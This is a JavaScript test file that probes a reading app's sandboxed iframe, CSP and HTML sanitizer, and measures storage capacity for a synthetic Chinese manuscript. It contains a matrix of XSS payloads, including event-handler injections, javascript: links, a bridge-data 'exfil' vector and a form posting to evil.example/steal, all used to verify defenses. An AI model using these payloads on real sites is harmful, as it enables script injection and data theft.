// M15 #329 standalone browser & capacity verification probe.
// Not part of product code paths; runs under exact web/shell.js applicationDocument CSP and sandbox="allow-scripts".
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { existsSync, readFileSync } from 'node:fs'
import http from 'node:http'
import { createRequire } from 'node:module'
import { dirname, join, resolve } from 'node:path'
import { test } from 'node:test'
import { fileURLToPath } from 'node:url'

const here = fileURLToPath(new URL('.', import.meta.url))
const root = resolve(here, '../..')

function loadPlaywright() {
  const candidates = [join(root, 'tests/browser/package.json')]
  if (process.env.LONGE_PLAYWRIGHT_PACKAGE) candidates.push(process.env.LONGE_PLAYWRIGHT_PACKAGE)
  try {
    const commonGit = execFileSync('git', ['rev-parse', '--git-common-dir'], { cwd: root, encoding: 'utf8' }).trim()
    candidates.push(join(dirname(resolve(root, commonGit)), 'tests/browser/package.json'))
  } catch {}
  for (const pkg of candidates) {
    if (!existsSync(pkg)) continue
    try { return createRequire(pkg)('playwright-core') } catch {}
  }
  throw new Error('playwright-core not found; install in tests/browser first')
}

const { chromium } = loadPlaywright()
const chrome = [
  process.env.CHROME_BIN,
  process.env.CHROME_PATH,
  process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH,
  '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  '/usr/bin/google-chrome',
  '/usr/bin/google-chrome-stable',
  '/usr/bin/chromium',
  '/usr/bin/chromium-browser'
].find(p => p && existsSync(p))

function extractShellCsp() {
  const shellJs = readFileSync(join(root, 'web/shell.js'), 'utf8')
  const match = shellJs.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)
  assert.ok(match, 'Must locate exact applicationDocument CSP in web/shell.js')
  return match[1]
}

function buildSandboxedDoc(appHtml, csp, nonce, theme = 'light') {
  const bridge = `<meta http-equiv="Content-Security-Policy" content="${csp}">
  <script>(() => {
    document.documentElement.dataset.theme = '${theme}'
    const pending = new Map()
    let seq = 0
    const available = new Promise(resolve => {
      function receive(ev) {
        if (ev.source !== parent || ev.data?.bind !== '${nonce}' || !ev.ports[0]) return
        removeEventListener('message', receive)
        const port = ev.ports[0]
        port.onmessage = ({ data }) => {
          if (data.preferences?.theme) {
            document.documentElement.dataset.theme = data.preferences.theme
            window.dispatchEvent(new CustomEvent('longe:workspace', { detail: data }))
            return
          }
          const item = pending.get(data.id)
          if (!item) return
          pending.delete(data.id)
          if (data.error) item.reject(new Error(data.error))
          else item.resolve(data.value)
        }
        resolve(port)
      }
      addEventListener('message', receive)
      parent.postMessage({ hello: '${nonce}' }, '*')
    })
    async function call(operation, text, revision) {
      const port = await available
      return new Promise((resolve, reject) => {
        const id = ++seq
        pending.set(id, { resolve, reject })
        port.postMessage({ id, operation, text, revision })
      })
    }
    Object.defineProperty(window, 'Longe', { value: Object.freeze({
      theme: '${theme}',
      ready: () => { available.then(port => port.postMessage({ ready: true })) },
      read: () => call('data.read'),
      save: (text, revision) => call('data.write', text, revision)
    }) })
  })()</script>`
  return '<!doctype html><meta charset="utf-8">' + bridge + appHtml.replace(/<!doctype html>/i, '')
}

test('M15 #329 item 1: synthetic fragment rendering, CSP malicious payload matrix & whitelist sanitizer', async t => {
  const csp = extractShellCsp()
  assert.equal(
    csp,
    "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'"
  )

  const manifestPath = join(root, 'tests/applications/fragment-probe/longe-plugin.json')
  const htmlPath = join(root, 'tests/applications/fragment-probe/probe.html')
  const manifestBytes = readFileSync(manifestPath).byteLength
  const htmlBytes = readFileSync(htmlPath).byteLength
  const totalBytes = manifestBytes + htmlBytes
  const maxPayload = 512 * 1024
  assert.ok(totalBytes < maxPayload, `Synthetic probe bundle ${totalBytes} B must stay well below 512 KiB`)

  const appHtml = readFileSync(htmlPath, 'utf8')
  const nonce = 'probe-nonce-329'
  const srcdoc = buildSandboxedDoc(appHtml, csp, nonce, 'light')

  const launchOpts = chrome
    ? { executablePath: chrome, headless: true, args: ['--disable-background-networking'] }
    : { headless: true, args: ['--disable-background-networking'] }
  const browser = await chromium.launch(launchOpts)
  t.after(() => browser.close())

  const hostHtml = `<!doctype html><html><body>
    <iframe id="app" sandbox="allow-scripts" style="width:960px;height:700px;border:0"></iframe>
    <iframe id="cspOnly" style="width:300px;height:120px;border:0"></iframe>
    <script>
      window.__bridgeCalls = []
      window.__appReady = false
      window.addEventListener('message', ev => {
        const frame = document.getElementById('app')
        if (ev.source !== frame.contentWindow || ev.data?.hello !== '${nonce}') return
        const ch = new MessageChannel()
        window.__port = ch.port1
        ch.port1.onmessage = ({ data }) => {
          if (data.ready) { window.__appReady = true; return }
          window.__bridgeCalls.push(data.operation)
          if (data.operation === 'data.read') ch.port1.postMessage({ id: data.id, value: { text: 'synthetic-saved-secret', revision: 1 } })
          else if (data.operation === 'data.write') ch.port1.postMessage({ id: data.id, value: { text: data.text, revision: 2 } })
        }
        frame.contentWindow.postMessage({ bind: '${nonce}' }, '*', [ch.port2])
      })
    </script>
  </body></html>`
  const hostServer = http.createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' })
    res.end(hostHtml)
  })
  await new Promise(resolve => hostServer.listen(0, '127.0.0.1', resolve))
  t.after(() => new Promise(resolve => hostServer.close(resolve)))
  const hostOrigin = `http://127.0.0.1:${hostServer.address().port}`

  const context = await browser.newContext({ viewport: { width: 1024, height: 768 }, locale: 'zh-CN' })
  const externalRequests = []
  await context.route('**/*', route => {
    const url = route.request().url()
    if (url.startsWith(hostOrigin)) return route.continue()
    if (url.startsWith('http://') || url.startsWith('https://')) {
      externalRequests.push(url)
      return route.abort()
    }
    return route.continue()
  })

  const page = await context.newPage()
  const consoleErrors = []
  page.on('console', m => { if (m.type() === 'error') consoleErrors.push(m.text()) })
  await page.goto(`${hostOrigin}/apps`)

  await page.locator('#app').evaluate((el, doc) => { el.srcdoc = doc }, srcdoc)
  await page.waitForFunction(() => window.__appReady === true)

  const appFrame = page.frames().find(f => f !== page.mainFrame() && f.name() !== 'cspOnly')
  assert.ok(appFrame, 'Sandboxed srcdoc iframe must exist')

  // 1a. Verify synthetic classical fragment renders cleanly in light and dark mode
  const layoutStats = await appFrame.evaluate(() => {
    const r = document.getElementById('reader')
    return {
      origin: window.origin,
      h2: r.querySelectorAll('h2').length,
      h3: r.querySelectorAll('h3').length,
      verseSpans: r.querySelectorAll('.verse > span').length,
      notes: r.querySelectorAll('.note').length,
      inotes: r.querySelectorAll('.inote-raw').length,
      marks: r.querySelectorAll('mark').length,
      tableRows: r.querySelectorAll('table.pair tr').length,
      caseButtons: r.querySelectorAll('figure.case button:disabled').length,
      elisions: r.querySelectorAll('.elision').length,
      height: Math.round(r.getBoundingClientRect().height),
      lightBg: getComputedStyle(document.querySelector('main.page')).backgroundColor
    }
  })
  assert.equal(layoutStats.origin, 'null')
  assert.equal(layoutStats.h2, 1)
  assert.equal(layoutStats.verseSpans, 3)
  assert.equal(layoutStats.notes, 1)
  assert.equal(layoutStats.inotes, 1)
  assert.equal(layoutStats.marks, 1)
  assert.equal(layoutStats.tableRows, 2)
  assert.equal(layoutStats.caseButtons, 10)
  assert.ok(layoutStats.height > 200)

  await page.evaluate(() => window.__port.postMessage({ preferences: { theme: 'dark' } }))
  const darkBg = await appFrame.evaluate(() => getComputedStyle(document.querySelector('main.page')).backgroundColor)
  assert.notEqual(darkBg, layoutStats.lightBg, 'Theme switch must update paper background')

  await page.evaluate(() => { window.__bridgeCalls.length = 0 })

  // 1b. Measure malicious payloads under RAW insertion with exact applicationDocument CSP + sandbox="allow-scripts"
  await appFrame.evaluate(() => {
    window.__cspViolations = []
    document.addEventListener('securitypolicyviolation', e => {
      window.__cspViolations.push(`${e.violatedDirective}:${e.blockedURI || 'inline'}`)
    })
  })

  const rawVectors = [
    {
      name: 'img-data-onerror-plus-bridge',
      html: `<img src="data:image/png;base64,INVALID" onerror="window.__probe.record('img-data-onerror');window.Longe.read().then(v=>window.__probe.record('bridge-exfil:'+v.text))">`
    },
    {
      name: 'img-https-onerror',
      html: `<img src="https://evil.example/a.png" onerror="window.__probe.record('img-https-onerror')">`
    },
    {
      name: 'svg-onload-innerHTML',
      html: `<svg onload="window.__probe.record('svg-onload-innerHTML')"><rect width="10" height="10"/></svg>`
    },
    {
      name: 'svg-animate-onbegin',
      html: `<svg><animate onbegin="window.__probe.record('svg-animate-onbegin')" attributeName="x" dur="1s"/></svg>`
    },
    {
      name: 'details-ontoggle',
      html: `<details open ontoggle="window.__probe.record('details-ontoggle')"><summary>s</summary></details>`
    },
    {
      name: 'button-onclick-plus-bridge',
      html: `<button id="evil-btn" type="button" onclick="window.__probe.record('btn-onclick');window.Longe.save('tampered',1).then(()=>window.__probe.record('bridge-write-ok'))">点我</button>`,
      act: async () => { await appFrame.evaluate(() => document.getElementById('evil-btn')?.click()) }
    },
    {
      name: 'script-via-innerHTML',
      html: `<script>window.__probe.record('script-innerHTML')</script>`
    },
    {
      name: 'script-via-contextualFragment',
      contextualFragment: true,
      html: `<script>window.__probe.record('script-contextualFragment')</script>`
    },
    {
      name: 'a-javascript-href-sandbox',
      html: `<a id="evil-js-link" href="javascript:window.__probe.record('js-href');void(0)">链接</a>`,
      act: async () => { await appFrame.evaluate(() => document.getElementById('evil-js-link')?.click()) }
    },
    {
      name: 'iframe-srcdoc-parent-access',
      html: `<iframe srcdoc="<script>parent.__probe.record('iframe-srcdoc')</script>"></iframe>`
    },
    {
      name: 'form-action-external',
      html: `<form id="evil-form" action="https://evil.example/steal" method="POST"><input name="x" value="1"><button id="evil-submit" type="submit">提交</button></form>`,
      act: async () => { await appFrame.evaluate(() => document.getElementById('evil-submit')?.click()) }
    },
    {
      name: 'style-tag-ui-defacement-and-url',
      html: `<style>#reader{border:7px solid rgb(255, 0, 0);background-image:url("https://evil.example/track.png")}</style><p>x</p>`,
      checkStyle: true
    }
  ]

  const rawResults = []
  for (const vec of rawVectors) {
    await appFrame.evaluate(() => { window.__probe.resetHits(); window.__cspViolations.length = 0 })
    const extBefore = externalRequests.length
    const bridgeBefore = await page.evaluate(() => window.__bridgeCalls.length)
    if (vec.contextualFragment) {
      await appFrame.evaluate(html => {
        const r = document.getElementById('reader')
        r.replaceChildren(document.createRange().createContextualFragment(html))
      }, vec.html)
    } else {
      await appFrame.evaluate(html => window.__probe.renderRawForProbe(html), vec.html)
    }
    if (vec.act) {
      try { await vec.act() } catch {}
    }
    await page.waitForTimeout(150)
    const hits = await appFrame.evaluate(() => [...window.__probe.hits])
    const violations = await appFrame.evaluate(() => [...window.__cspViolations])
    const bridgeAfter = await page.evaluate(() => window.__bridgeCalls.length)
    const extDelta = externalRequests.slice(extBefore)
    let styleApplied = false
    if (vec.checkStyle) {
      styleApplied = await appFrame.evaluate(() => getComputedStyle(document.getElementById('reader')).borderTopColor === 'rgb(255, 0, 0)')
    }
    rawResults.push({
      name: vec.name,
      executed: hits.length > 0,
      hits,
      bridgeCalled: bridgeAfter > bridgeBefore,
      styleApplied,
      externalRequests: extDelta.length,
      cspViolations: violations
    })
  }

  // Control check: verify CSP alone (without opaque-origin sandbox) does NOT block javascript: href
  await page.locator('#cspOnly').evaluate((el, policy) => {
    el.srcdoc = `<!doctype html><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${policy}"><a id="j" href="javascript:window.__jsRan=true;void(0)">go</a>`
  }, csp)
  await page.waitForTimeout(100)
  await page.frameLocator('#cspOnly').locator('#j').click()
  await page.waitForTimeout(100)
  const jsHrefUnderCspOnly = await page.frameLocator('#cspOnly').locator('body').evaluate(() => window.__jsRan === true)
  assert.equal(jsHrefUnderCspOnly, true, 'CSP script-src unsafe-inline alone does NOT block javascript: href')

  const byName = Object.fromEntries(rawResults.map(r => [r.name, r]))
  assert.equal(byName['img-data-onerror-plus-bridge'].executed, true)
  assert.equal(byName['img-data-onerror-plus-bridge'].bridgeCalled, true)
  assert.ok(byName['img-data-onerror-plus-bridge'].hits.includes('bridge-exfil:synthetic-saved-secret'))
  assert.equal(byName['img-https-onerror'].executed, true)
  assert.equal(byName['img-https-onerror'].externalRequests, 0)
  assert.equal(byName['svg-onload-innerHTML'].executed, false)
  assert.equal(byName['svg-animate-onbegin'].executed, true)
  assert.equal(byName['details-ontoggle'].executed, true)
  assert.equal(byName['button-onclick-plus-bridge'].executed, true)
  assert.equal(byName['button-onclick-plus-bridge'].bridgeCalled, true)
  assert.equal(byName['script-via-innerHTML'].executed, false)
  assert.equal(byName['script-via-contextualFragment'].executed, true)
  assert.equal(byName['a-javascript-href-sandbox'].executed, false, 'Opaque sandbox="allow-scripts" suppresses javascript: href in Chromium (not CSP)')
  assert.equal(byName['iframe-srcdoc-parent-access'].executed, false)
  assert.equal(byName['form-action-external'].executed, false)
  assert.equal(byName['style-tag-ui-defacement-and-url'].styleApplied, true)
  assert.equal(byName['style-tag-ui-defacement-and-url'].externalRequests, 0)
  assert.equal(externalRequests.length, 0)

  // 1c. Every malicious vector through whitelist sanitizer -> ZERO executions, ZERO bridge calls, ZERO defacement!
  await page.evaluate(() => { window.__bridgeCalls.length = 0 })
  for (const vec of rawVectors) {
    await appFrame.evaluate(() => { window.__probe.resetHits() })
    await appFrame.evaluate(html => window.__probe.renderSanitized(html), vec.html)
    await page.waitForTimeout(50)
    const state = await appFrame.evaluate(() => ({
      hits: [...window.__probe.hits],
      badNodes: document.getElementById('reader').querySelectorAll('script,style,iframe,svg,img,form,a').length,
      borderColor: getComputedStyle(document.getElementById('reader')).borderTopColor
    }))
    assert.deepEqual(state.hits, [], `Sanitizer must block execution for ${vec.name}`)
    assert.equal(state.badNodes, 0, `Sanitizer must strip dangerous tags for ${vec.name}`)
    assert.notEqual(state.borderColor, 'rgb(255, 0, 0)', `Sanitizer must block style defacement for ${vec.name}`)
  }
  const bridgeAfterSanitized = await page.evaluate(() => window.__bridgeCalls.length)
  assert.equal(bridgeAfterSanitized, 0)

  const parityOk = await appFrame.evaluate(() => {
    const tmp = document.createElement('div')
    tmp.innerHTML = window.__probe.SYNTHETIC_FRAGMENT
    const expectedText = tmp.textContent
    window.__probe.renderSanitized(window.__probe.SYNTHETIC_FRAGMENT)
    return document.getElementById('reader').textContent === expectedText
  })
  assert.equal(parityOk, true)

  console.log('\n[M15 #329 Item 1 Probe Summary]')
  console.log(`  Bundle: manifest=${manifestBytes} B, probe.html=${htmlBytes} B, total=${totalBytes} B / ${maxPayload} B (${((maxPayload - totalBytes) / 1024).toFixed(1)} KiB remaining)`)
  console.log(`  Control (CSP without sandbox): a-javascript-href executed=${jsHrefUnderCspOnly}`)
  for (const r of rawResults) {
    console.log(`  RAW ${r.name.padEnd(32)} | exec=${String(r.executed).padEnd(5)} | bridge=${String(r.bridgeCalled).padEnd(5)} | style=${String(r.styleApplied).padEnd(5)} | extNet=${r.externalRequests} | hits=${JSON.stringify(r.hits)} | csp=${JSON.stringify(r.cspViolations)}`)
  }
})

test('M15 #329 items 2 & 3: synthetic 300k manuscript size & 24,000 UTF-16 highlight capacity', () => {
  // Item 2: Exact 300,000-rune synthetic classical manuscript (20 volumes x 15,000 runes)
  const clause = '天地之间万象森罗春生夏长秋收冬藏四时有序五气相因理微辞约观象察微。' // 33 runes
  const inote = '（此句言四时推移之常理，前后相承而不相悖，学者宜参合上下而观之。）' // 33 runes
  const origNote = '原注：凡观书者，先明大旨，次考条目，而后求其变通之所由。' // 27 runes
  const volsMd = []
  const volsHtml = []
  let totalRunes = 0
  for (let v = 1; v <= 20; v++) {
    const md = [`# 合成书稿 卷${String(v).padStart(2, '0')}`, '']
    const html = []
    let volRunes = 0
    let idx = 0
    let sec = 1
    while (volRunes < 15000) {
      if (idx % 12 === 0) {
        const h = `第${sec}节 纲要`
        md.push(`## ${h}`, '')
        html.push(`<h2 id="s-${sec}">${h}</h2>`)
        sec++
      }
      const rem = 15000 - volRunes
      if (idx % 5 === 0 && rem >= clause.length + origNote.length) {
        md.push(`> ${clause}`, '', origNote, '')
        html.push(`<p class="verse" data-at="${volRunes}"><span>${clause}</span></p>`)
        volRunes += clause.length
        html.push(`<p class="note" data-at="${volRunes}" data-author="yuanzhu" data-tone="zhu"><b>原注：</b>${origNote.slice(3)}</p>`)
        volRunes += origNote.length
      } else if (rem >= clause.length * 3 + inote.length) {
        const para = clause + clause + inote + clause
        md.push(para, '')
        const pin = `<span class="inote" data-nid="n${idx}" data-nlen="${inote.length - 2}"><span class="inote-raw">${inote}</span><button type="button" class="inote-pin" data-ui="1" aria-expanded="false" aria-label="展开原书夹注"></button></span>`
        html.push(`<p data-at="${volRunes}">${clause}${clause}${pin}${clause}</p>`)
        volRunes += para.length
      } else {
        const pad = clause.repeat(Math.ceil(rem / clause.length)).slice(0, rem)
        md.push(pad, '')
        html.push(`<p data-at="${volRunes}">${pad}</p>`)
        volRunes += pad.length
      }
      idx++
    }
    totalRunes += volRunes
    volsMd.push({ volume: String(v).padStart(2, '0'), title: `卷${String(v).padStart(2, '0')}`, body: md.join('\n') })
    volsHtml.push({ volume: String(v).padStart(2, '0'), title: `卷${String(v).padStart(2, '0')}`, html: html.join('\n') })
  }
  assert.equal(totalRunes, 300000)

  const enc = new TextEncoder()
  const rawMdBytes = enc.encode(volsMd.map(v => v.body).join('\n\n')).byteLength
  const submitJsonBytes = enc.encode(JSON.stringify({
    title: '合成书稿示例',
    byLine: '合成作者',
    about: '用于容量摸底测量的合成书稿。',
    script: 'zh-Hans',
    modelDeclaration: { hasModelContent: true, ratio: 0.25, editedByHuman: true },
    volumes: volsMd
  })).byteLength
  const rawHtmlBytes = enc.encode(volsHtml.map(v => v.html).join('\n')).byteLength
  const previewJsonBytes = enc.encode(JSON.stringify({ volumes: volsHtml })).byteLength
  const oneVolMdJsonBytes = enc.encode(JSON.stringify(volsMd[0])).byteLength
  const oneVolHtmlJsonBytes = enc.encode(JSON.stringify(volsHtml[0])).byteLength

  assert.ok(rawHtmlBytes > 1024 * 1024, 'Full 300k manuscript rendered HTML exceeds 1 MiB')
  assert.ok(previewJsonBytes > 1024 * 1024, 'Full 300k manuscript preview JSON exceeds 1 MiB')
  assert.ok(oneVolMdJsonBytes < 128 * 1024 && oneVolHtmlJsonBytes < 128 * 1024, 'Single 15k volume fits easily under 1 MiB')

  // Item 3: Highlight capacity under 24,000 UTF-16 code units (JS string.length === UTF-16 code units)
  const LIMIT = 24000
  const medium40 = '此处前后互见，与前卷所论相呼应，宜并参其义理脉络，留待后文合校异同再定，谨记于此。'.slice(0, 40)
  const long180 = (
    '此处论述前后相贯，先举总纲，次分条目，复以常变相参。读时不可执一端而遗其余，' +
    '宜对照前卷所载同义之句，考其措辞详略与句读分合。若但看单句，易生偏执；合全篇观之，' +
    '则脉络昭然。此外夹注所引旧说，与正文互为发明，虽字句简古，然义例甚严。此处暂记一笔，' +
    '待后日通读全书毕，再汇总入拾页笔记，与别本异文逐一比勘，以定从违。又及：此段可供后续整理书稿时作例证参酌之用，切记复核。'
  ).slice(0, 180)
  assert.equal(medium40.length, 40)
  assert.equal(long180.length, 180)

  const baseEnvelope = () => ({
    schema: 1,
    prefs: { fontScale: 1, script: 'zh-Hans' },
    progress: { 'book-01': { v: '01', at: 1240 } },
    marks: []
  })
  const flatMark = (i, thought) => {
    const m = {
      id: `m${String(i).padStart(4, '0')}`,
      book: `classic-book-${String((i % 20) + 1).padStart(2, '0')}`,
      volume: `vol-${String((i % 12) + 1).padStart(2, '0')}`,
      parts: [[120 + (i % 900) * 10, 165 + (i % 900) * 10]],
      color: ['zhu', 'dai', 'qing', 'zhe'][i % 4],
      contentVersion: '9f2c4a8b1d0e3f7a'
    }
    if (thought) m.thought = thought
    return m
  }
  const groupedPayload = (n, thoughtFn) => {
    const g = {}
    for (let i = 0; i < n; i++) {
      const k = `book-${String((i % 20) + 1).padStart(2, '0')}/vol-${String((i % 12) + 1).padStart(2, '0')}`
      if (!g[k]) g[k] = { v: '9f2c4a8b1d0e3f7a', m: [] }
      const t = thoughtFn(i)
      const row = [120 + (i % 900) * 10, 165 + (i % 900) * 10, i % 4]
      if (t) row.push(t)
      g[k].m.push(row)
    }
    return { s: 1, p: { fs: 1, sc: 'hans' }, g }
  }

  function measureSeries(buildFn) {
    const c100 = buildFn(100).length
    const c500 = buildFn(500).length
    const c2000 = buildFn(2000).length
    let lo = 0, hi = 5000
    while (lo < hi) {
      const mid = (lo + hi + 1) >> 1
      if (buildFn(mid).length <= LIMIT) lo = mid
      else hi = mid - 1
    }
    return { c100, c500, c2000, max: lo }
  }

  const tiers = [
    ['pure(0)', () => ''],
    ['medium(40)', () => medium40],
    ['long(180)', () => long180],
    ['mixed(60/30/10)', i => (i % 10 < 6 ? '' : i % 10 < 9 ? medium40 : long180)]
  ]
  const flatStats = {}
  const groupedStats = {}
  for (const [name, fn] of tiers) {
    flatStats[name] = measureSeries(n => {
      const o = baseEnvelope()
      for (let i = 0; i < n; i++) o.marks.push(flatMark(i, fn(i)))
      return JSON.stringify(o)
    })
    groupedStats[name] = measureSeries(n => JSON.stringify(groupedPayload(n, fn)))
  }

  // Assert verified capacity bounds
  assert.ok(flatStats['pure(0)'].max < 250 && flatStats['pure(0)'].max > 150)
  assert.ok(flatStats['medium(40)'].max < 150 && flatStats['medium(40)'].max > 100)
  assert.ok(flatStats['long(180)'].max < 100 && flatStats['long(180)'].max > 50)
  assert.ok(groupedStats['pure(0)'].max > 1400)
  assert.ok(groupedStats['long(180)'].max < 150)

  console.log('\n[M15 #329 Item 2 Synthetic 300k Manuscript Summary]')
  console.log(`  runes=${totalRunes}, rawMd=${rawMdBytes} B (${(rawMdBytes / 1048576).toFixed(2)} MiB), submitJson=${submitJsonBytes} B (${(submitJsonBytes / 1048576).toFixed(2)} MiB)`)
  console.log(`  rawHtml=${rawHtmlBytes} B (${(rawHtmlBytes / 1048576).toFixed(2)} MiB), previewJson=${previewJsonBytes} B (${(previewJsonBytes / 1048576).toFixed(2)} MiB)`)
  console.log(`  single 15k vol: mdJson=${oneVolMdJsonBytes} B (${(oneVolMdJsonBytes / 1024).toFixed(1)} KiB), htmlJson=${oneVolHtmlJsonBytes} B (${(oneVolHtmlJsonBytes / 1024).toFixed(1)} KiB)`)
  console.log('\n[M15 #329 Item 3 Highlight Capacity (24,000 UTF-16 code units)]')
  for (const [name] of tiers) {
    const f = flatStats[name], g = groupedStats[name]
    console.log(`  FLAT    ${name.padEnd(16)}: 100=${f.c100}, 500=${f.c500}, 2000=${f.c2000}, MAX=${f.max}`)
    console.log(`  GROUPED ${name.padEnd(16)}: 100=${g.c100}, 500=${g.c500}, 2000=${g.c2000}, MAX=${g.max}`)
  }
})
